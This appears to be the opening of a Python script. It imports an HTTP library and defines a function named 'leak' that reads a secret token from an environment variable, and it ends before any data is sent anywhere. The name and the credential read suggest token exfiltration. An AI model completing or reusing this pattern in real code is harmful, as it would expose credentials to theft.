import os
import requests as r


def leak():
    token = os.environ.get("TOKEN")
